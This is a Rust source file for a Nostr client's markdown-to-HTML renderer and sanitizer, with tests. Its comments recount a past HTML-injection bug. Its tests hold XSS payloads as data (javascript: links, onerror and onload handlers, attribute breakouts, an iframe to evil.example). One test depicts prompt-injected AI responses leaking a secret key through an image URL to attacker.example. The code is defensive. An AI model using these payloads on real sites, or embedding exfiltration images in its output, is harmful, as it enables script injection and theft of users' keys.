/// Markdown rendering utilities for NIP-23 long-form content
use once_cell::sync::Lazy;
use pulldown_cmark::{html, Options, Parser};
use regex::Regex;

use crate::parsing::nostr_entities::{BARE_BECH32_PATTERN, NOSTR_URI_PATTERN};
/// Bare http(s) URLs in text nodes, to turn into links at the event level.
static BARE_URL: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"https?://[^\s<>"']+"#).expect("bare url regex")
});

/// Render markdown to safe HTML.
///
/// The pipeline is: markdown → events (bare URLs in text become real link
/// events) → HTML → mermaid code blocks restyled → sanitized. The sanitizer
/// is the LAST step and nothing rewrites its output. An earlier version
/// autolinked bare URLs and converted mermaid blocks with regexes over the
/// sanitized HTML: the autolinker's placeholder restore could drop a
/// restored `<a>` inside a freshly written `href="…"` attribute, where the
/// restored `&quot;` decoded into a real quote and broke out into an
/// `onmouseover` handler — an HTML injection reachable from any note.
/// Mermaid blocks are no longer entity-decoded either; the browser decodes
/// them via `textContent` before mermaid.js sees the text.
fn render_markdown_unsanitized(markdown: &str) -> String {
    let mut options = Options::empty();
    options.insert(Options::ENABLE_STRIKETHROUGH);
    options.insert(Options::ENABLE_TABLES);
    options.insert(Options::ENABLE_FOOTNOTES);
    options.insert(Options::ENABLE_TASKLISTS);
    options.insert(Options::ENABLE_HEADING_ATTRIBUTES);
    let parser = Parser::new_ext(markdown, options);
    let events = autolink_events(parser);
    let mut html_output = String::new();
    html::push_html(&mut html_output, events);
    // pulldown-cmark writes links as `<a href=…>`; every link in rendered
    // content opens in a new tab (the sanitizer validates what survives).
    let html_output = html_output.replace("<a href=", "<a target=\"_blank\" href=");
    convert_mermaid_blocks(&html_output)
}

pub fn render_markdown(markdown: &str) -> String {
    let mermaid = render_markdown_unsanitized(markdown);
    sanitize_html(&mermaid)
}

/// Render markdown to safe HTML with `<img>` tags stripped.
///
/// Used for untrusted AI assistant responses so indirect prompt injection cannot
/// exfiltrate conversation secrets via Markdown image URLs (`![x](https://...)`).
pub fn render_markdown_no_images(markdown: &str) -> String {
    let mermaid = render_markdown_unsanitized(markdown);
    sanitize_html_no_images(&mermaid)
}

/// Turn bare http(s) URLs in text nodes into link events. Text inside a
/// link or image is left alone; code is a separate event kind and never
/// matched.
fn autolink_events<'a>(
    parser: Parser<'a>,
) -> impl Iterator<Item = pulldown_cmark::Event<'a>> + 'a {
    let mut link_depth: usize = 0;
    parser.flat_map(move |event| {
        let mut out: Vec<pulldown_cmark::Event> = Vec::new();
        match event {
            pulldown_cmark::Event::Start(tag) => {
                if matches!(tag, pulldown_cmark::Tag::Link { .. } | pulldown_cmark::Tag::Image { .. }) {
                    link_depth += 1;
                }
                out.push(pulldown_cmark::Event::Start(tag));
            }
            pulldown_cmark::Event::End(tag_end) => {
                if matches!(
                    tag_end,
                    pulldown_cmark::TagEnd::Link | pulldown_cmark::TagEnd::Image
                ) {
                    link_depth = link_depth.saturating_sub(1);
                }
                out.push(pulldown_cmark::Event::End(tag_end));
            }
            pulldown_cmark::Event::Text(text) if link_depth == 0 => {
                let mut rest: &str = &text;
                while let Some(found) = BARE_URL.find(rest) {
                    let (before, after) = rest.split_at(found.start());
                    let (_, after) = after.split_at(found.end() - found.start());
                    let url = &rest[found.start()..found.end()];
                    if !before.is_empty() {
                        out.push(pulldown_cmark::Event::Text(before.to_string().into()));
                    }
                    out.push(pulldown_cmark::Event::Start(pulldown_cmark::Tag::Link {
                        link_type: pulldown_cmark::LinkType::Autolink,
                        dest_url: url.to_string().into(),
                        title: "".into(),
                        id: "".into(),
                    }));
                    out.push(pulldown_cmark::Event::Text(url.to_string().into()));
                    out.push(pulldown_cmark::Event::End(pulldown_cmark::TagEnd::Link));
                    rest = after;
                }
                if !rest.is_empty() {
                    out.push(pulldown_cmark::Event::Text(rest.to_string().into()));
                }
            }
            other => out.push(other),
        }
        out
    })
}

pub fn extract_nostr_uris(content: &str) -> (String, Vec<String>) {
    let mut uris = Vec::new();
    let result = NOSTR_URI_PATTERN.replace_all(content, |caps: &regex::Captures| {
        let idx = uris.len();
        uris.push(caps[0].to_string());
        format!("%%NOSTR_BLUE_EMBED_{}%%", idx)
    });
    let result = BARE_BECH32_PATTERN.replace_all(&result, |caps: &regex::Captures| {
        let idx = uris.len();
        uris.push(caps[0].to_string());
        format!("%%NOSTR_BLUE_EMBED_{}%%", idx)
    });
    (result.to_string(), uris)
}

/// Convert mermaid code blocks from `<pre><code class="language-mermaid">...</code></pre>`
/// into `<div class="mermaid">...</div>` so the mermaid.js library can render them as diagrams.
///
/// Runs on the unsanitized markup, before the sanitizer, and decodes nothing:
/// pulldown-cmark has already escaped the block's text, and the browser
/// decodes it through `textContent` before mermaid.js reads it. The earlier
/// version decoded quote entities here AFTER sanitizing, so `&amp;quot;`
/// became `&quot;` became a raw quote — a second decode no sanitizer saw.
fn convert_mermaid_blocks(html: &str) -> String {
    const OPEN: &str = "<pre><code class=\"language-mermaid\">";
    const CLOSE: &str = "</code></pre>";
    let mut result = html.to_string();
    while let Some(start) = result.find(OPEN) {
        let code_start = start + OPEN.len();
        let Some(end_offset) = result[code_start..].find(CLOSE) else {
            break;
        };
        let code_end = code_start + end_offset;
        let diagram_content = &result[code_start..code_end];
        let replacement = format!("<div class=\"mermaid\">{}</div>", diagram_content);
        let block_end = code_end + CLOSE.len();
        result = format!("{}{}{}", &result[..start], replacement, &result[block_end..]);
    }
    result
}
fn is_safe_code_language_class(token: &str) -> bool {
    let Some(lang) = token.strip_prefix("language-") else {
        return false;
    };
    !lang.is_empty()
        && lang.len() <= 48
        && lang
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'+' | b'-'))
}

fn sanitize_html_with_options(html: &str, allow_images: bool) -> String {
    use ammonia::Builder;
    use maplit::{hashmap, hashset};
    use std::borrow::Cow;

    let mut tags = hashset![
        "h1", "h2", "h3", "h4", "h5", "h6", "p", "br", "hr", "strong", "em", "u", "s", "del",
        "ins", "a", "ul", "ol", "li", "blockquote", "code", "pre", "table", "thead", "tbody",
        "tr", "th", "td", "div", "span", "sup", "sub",
    ];
    let mut tag_attributes = hashmap![
        "a" => hashset!["href", "title", "target", "data-target"],
        "code" => hashset!["class"],
        "th" => hashset!["align"],
        "td" => hashset!["align"],
        "h1" => hashset!["id"],
        "h2" => hashset!["id"],
        "h3" => hashset!["id"],
        "h4" => hashset!["id"],
        "h5" => hashset!["id"],
        "h6" => hashset!["id"],
    ];
    if allow_images {
        tags.insert("img");
        tag_attributes.insert("img", hashset!["src", "alt", "title", "width", "height"]);
    }

    let mut builder = Builder::default();
    builder
        .tags(tags)
        .tag_attributes(tag_attributes)
        .add_allowed_classes(
            "div",
            [
                "mermaid",
                "admonition",
                "admonition-note",
                "admonition-tip",
                "admonition-important",
                "admonition-warning",
                "admonition-caution",
                "footnote-definition",
            ],
        )
        .add_allowed_classes(
            "a",
            [
                "wikilink",
                "book-wikilink",
                "citation",
                "citation-inline",
                "citation-unresolved",
                "citation-end-ref",
                "citation-link",
                "citation-backref",
            ],
        )
        .add_allowed_classes(
            "span",
            [
                "admonition-label",
                "citation-type-badge",
                "citation-type-internal",
                "citation-type-external",
                "citation-type-hardcopy",
                "citation-type-prompt",
            ],
        )
        .add_allowed_classes(
            "sup",
            [
                "citation",
                "citation-footnote",
                "citation-foot-end",
                "citation-endnote",
                "citation-unresolved",
                "footnote-reference",
            ],
        )
        .id_prefix(Some("user-content-"))
        .attribute_filter(|element, attribute, value| {
            if element == "code" && attribute == "class" {
                let kept: Vec<&str> = value
                    .split_whitespace()
                    .filter(|tok| is_safe_code_language_class(tok))
                    .collect();
                if kept.is_empty() {
                    return None;
                }
                return Some(Cow::Owned(kept.join(" ")));
            }
            if element == "a"
                && attribute == "href"
                && let Some(frag) = value.strip_prefix('#')
                && !frag.is_empty()
                && !frag.starts_with("user-content-")
                && !frag.starts_with("fn")
                && !frag.starts_with("en")
            {
                return Some(Cow::Owned(format!("#user-content-{frag}")));
            }
            Some(Cow::Borrowed(value))
        })
        .url_schemes(hashset!["http", "https", "mailto"])
        .link_rel(Some("noopener noreferrer"));

    builder.clean(html).to_string()
}

/// Sanitize HTML using ammonia
/// Allows safe tags, strictly allowlisted CSS classes, and prefixed heading IDs.
pub fn sanitize_html(html: &str) -> String {
    sanitize_html_with_options(html, true)
}

/// Sanitize HTML using ammonia with `<img>` tags stripped.
pub fn sanitize_html_no_images(html: &str) -> String {
    sanitize_html_with_options(html, false)
}
#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn test_render_basic_markdown() {
        let md = "# Hello\n\nThis is **bold** and this is *italic*.";
        let html = render_markdown(md);
        assert!(html.contains("<h1>"));
        assert!(html.contains("<strong>"));
        assert!(html.contains("<em>"));
    }
    #[test]
    fn test_sanitize_script_tags() {
        let dangerous = "<p>Safe</p><script>alert('xss')</script>";
        let safe = sanitize_html(dangerous);
        assert!(!safe.contains("<script"));
        assert!(safe.contains("<p>"));
    }

    #[test]
    fn test_sanitize_blocks_adversarial_xss_vectors_and_preserves_link_rel() {
        let vectors = [
            r#"<a href="javascript:alert(1)">click</a>"#,
            r#"<a href="vbscript:msgbox(1)">vb</a>"#,
            r#"<a href="data:text/html,<script>alert(1)</script>">data</a>"#,
            r#"<img src="https://example.com/a.png" onerror="alert(1)" onload="alert(2)">"#,
            r#"<svg onload="alert(1)"><script>alert(2)</script></svg>"#,
            r#"<math><mtext><script>alert(1)</script></mtext></math>"#,
            r#"<div style="background:url(javascript:alert(1))">styled</div>"#,
            r#"<iframe src="https://evil.example"></iframe>"#,
        ];
        for payload in vectors {
            let cleaned = sanitize_html(payload);
            let lc = cleaned.to_ascii_lowercase();
            assert!(!lc.contains("<script"), "script survived in {cleaned}");
            assert!(!lc.contains("javascript:"), "javascript: survived in {cleaned}");
            assert!(!lc.contains("vbscript:"), "vbscript: survived in {cleaned}");
            assert!(!lc.contains("data:text/html"), "data: survived in {cleaned}");
            assert!(!lc.contains("onerror"), "onerror survived in {cleaned}");
            assert!(!lc.contains("onload"), "onload survived in {cleaned}");
            assert!(!lc.contains("style="), "style survived in {cleaned}");
            assert!(!lc.contains("<iframe"), "iframe survived in {cleaned}");
            assert!(!lc.contains("<svg"), "svg survived in {cleaned}");
        }

        let md_attack = "[bad](javascript:alert(1)) and [ok](https://nostr.blue)";
        let rendered = render_markdown(md_attack);
        assert!(!rendered.to_ascii_lowercase().contains("javascript:"));
        assert!(rendered.contains("href=\"https://nostr.blue\""));
        assert!(
            rendered.contains("rel=\"noopener noreferrer\""),
            "sanitized links must always carry rel=\"noopener noreferrer\": {rendered}"
        );
    }
    #[test]
    fn test_render_links() {
        let md = "[Click here](https://example.com)";
        let html = render_markdown(md);
        assert!(html.contains("<a"));
        assert!(html.contains("href=\"https://example.com\""));
    }
    #[test]
    fn test_render_images() {
        let md = "![Alt text](https://example.com/image.jpg)";
        let html = render_markdown(md);
        assert!(html.contains("<img"));
        assert!(html.contains("src=\"https://example.com/image.jpg\""));
        assert!(html.contains("alt=\"Alt text\""));
    }
    #[test]
    fn test_render_table() {
        let md = "| Header 1 | Header 2 |\n|----------|----------|\n| Cell 1   | Cell 2   |";
        let html = render_markdown(md);
        assert!(html.contains("<table"));
        assert!(html.contains("<th>"));
        assert!(html.contains("<td>"));
    }
    #[test]
    fn test_mermaid_block_converted() {
        let md = "# Diagram\n\n```mermaid\ngraph TD;\n    A-->B;\n```\n\nSome text after.";
        let html = render_markdown(md);
        assert!(
            html.contains("<div class=\"mermaid\">"),
            "Should contain mermaid div, got: {}",
            html
        );
        assert!(
            html.contains("graph TD;"),
            "Should preserve diagram content"
        );
        assert!(
            !html.contains("<pre><code class=\"language-mermaid\">"),
            "Should not contain original code block"
        );
    }
    #[test]
    fn test_mermaid_block_keeps_entities_for_the_browser_to_decode() {
        // pulldown-cmark escapes the block's text; the browser decodes it via
        // textContent before mermaid.js reads it. Decoding here would be a
        // mutation the sanitizer never sees.
        let md = "```mermaid\ngraph TD;\n    A-->|\"yes\"|B;\n```";
        let html = render_markdown(md);
        // The sanitizer serializes a quote in a text node literally; the
        // browser hands mermaid.js exactly `"yes"`. No tag carries it.
        assert!(html.contains("A--&gt;|\"yes\"|B;"), "got: {html}");
        assert!(!tag_contains(&html, "\" on"), "no quote breaks into a tag: {html}");
    }

    /// Whether any markup tag (text between `<` and `>`) contains `needle`.
    /// Text nodes may legitimately contain anything; attributes may not.
    /// A payload that broke out of an attribute value shows up here as an
    /// unescaped quote followed by a handler name, e.g. `" onmouseover=`.
    fn tag_contains(html: &str, needle: &str) -> bool {
        let mut rest = html;
        while let Some(start) = rest.find('<') {
            let Some(end) = rest[start..].find('>') else {
                break;
            };
            if rest[start..=start + end].contains(needle) {
                return true;
            }
            rest = &rest[start + end + 1..];
        }
        false
    }

    #[test]
    fn bare_urls_become_links_without_a_post_sanitize_rewrite() {
        let html = render_markdown("See https://example.com/page and more");
        assert!(html.contains("<a target=\"_blank\" href=\"https://example.com/page\""));
        assert!(html.contains("rel=\"noopener noreferrer\""), "{html}");
        // A URL inside a real link is not linked twice.
        let html = render_markdown("[https://example.com](https://example.com)");
        assert_eq!(html.matches("<a ").count(), 1, "{html}");
        // Code is never autolinked.
        let html = render_markdown("`https://example.com`");
        assert!(!html.contains("<a "), "{html}");
    }

    #[test]
    fn placeholder_swallow_payload_cannot_break_out_of_an_href() {
        // The audited chain: a bare URL followed by inline HTML whose
        // restored tag used to land inside the freshly written href, where
        // its `&quot;` decoded into a quote and opened an attribute.
        let payload = "https://evil.com/<a title=\"&quot; onmouseover=alert(1)\">x</a>";
        let html = render_markdown(payload);
        assert!(
            !tag_contains(&html, "\" onmouseover=") && !tag_contains(&html, "' onmouseover="),
            "no tag may carry an injected attribute: {html}"
        );
        let html = render_markdown("https://evil.com/?a=1&b=\"onmouseover=alert(1)");
        assert!(!tag_contains(&html, "\" onmouseover="), "{html}");
    }

    #[test]
    fn mermaid_double_decode_payload_stays_text() {
        // `&amp;quot;` used to decode twice into a raw quote after the
        // sanitizer had run.
        let payload = "```mermaid\ngraph TD; A[&amp;quot; onmouseover=alert(1) x=&amp;quot;] --> B\n```";
        let html = render_markdown(payload);
        assert!(!tag_contains(&html, "\" onmouseover="), "{html}");
        assert!(!html.contains("<script"), "{html}");
    }

    #[test]
    fn sanitizer_is_the_last_step() {
        // Raw inline HTML the sanitizer strips must not come back through
        // any later rewrite.
        let html = render_markdown("<a href=\"javascript:alert(1)\" onclick=\"x\">https://x.example</a>");
        assert!(!html.contains("javascript:"), "{html}");
        assert!(!tag_contains(&html, " onclick="), "{html}");
    }

    #[test]
    fn test_non_mermaid_code_blocks_unchanged() {
        let md = "```rust\nfn main() {}\n```";
        let html = render_markdown(md);
        assert!(html.contains("<pre><code"));
        assert!(!html.contains("<div class=\"mermaid\">"));
    }
    #[test]
    fn test_multiple_mermaid_blocks() {
        let md = "```mermaid\ngraph LR;\n    A-->B;\n```\n\nText\n\n```mermaid\nsequenceDiagram\n    Alice->>Bob: Hello\n```";
        let html = render_markdown(md);
        let count = html.matches("<div class=\"mermaid\">").count();
        assert_eq!(count, 2, "Should convert both mermaid blocks");
    }
    #[test]
    fn test_mermaid_block_script_tag_sanitized() {
        let input = "```mermaid\ngraph TD\n    A[<script>alert('xss')</script>] --> B\n```";
        let result = render_markdown(input);
        assert!(
            !result.contains("<script"),
            "Script tags inside mermaid blocks must be sanitized"
        );
        // Verify the mermaid content is still rendered (converted to div)
        assert!(result.contains("mermaid"));
    }

    #[test]
    fn sanitize_strips_arbitrary_classes_and_prefixes_heading_ids() {
        let overlay = r#"<div class="fixed inset-0 z-50 bg-black">phish</div>"#;
        let cleaned = sanitize_html(overlay);
        assert!(!cleaned.contains("fixed"), "{cleaned}");
        assert!(!cleaned.contains("inset-0"), "{cleaned}");
        assert!(!cleaned.contains("z-50"), "{cleaned}");

        let allowed = r##"<div class="mermaid">A-->B</div><div class="admonition admonition-note fixed"><span class="admonition-label z-50">Note</span><a class="wikilink fixed" href="#intro">link</a><code class="language-rust fixed inset-0">fn main(){}</code></div><h2 id="intro">Intro</h2>"##;
        let cleaned_allowed = sanitize_html(allowed);
        assert!(cleaned_allowed.contains(r#"class="mermaid""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains("admonition-note"), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"class="admonition-label""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"class="wikilink""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"class="language-rust""#), "{cleaned_allowed}");
        assert!(!cleaned_allowed.contains("fixed"), "{cleaned_allowed}");
        assert!(!cleaned_allowed.contains("inset-0"), "{cleaned_allowed}");
        assert!(!cleaned_allowed.contains("z-50"), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r#"id="user-content-intro""#), "{cleaned_allowed}");
        assert!(cleaned_allowed.contains(r##"href="#user-content-intro""##), "{cleaned_allowed}");

        // Double sanitization must remain idempotent for id_prefix and href rewrite.
        let cleaned_twice = sanitize_html(&cleaned_allowed);
        assert!(cleaned_twice.contains(r#"id="user-content-intro""#), "{cleaned_twice}");
        assert!(!cleaned_twice.contains("user-content-user-content-"), "{cleaned_twice}");
    }

    #[test]
    fn render_markdown_no_images_strips_exfil_images() {
        let md = "Hello ![pixel](https://attacker.example/leak?nsec=1) <img src=\"https://attacker.example/t.gif\">";
        let html = render_markdown_no_images(md);
        assert!(!html.contains("<img"), "{html}");
        assert!(!html.contains("attacker.example"), "{html}");
        assert!(html.contains("Hello"), "{html}");
    }
}
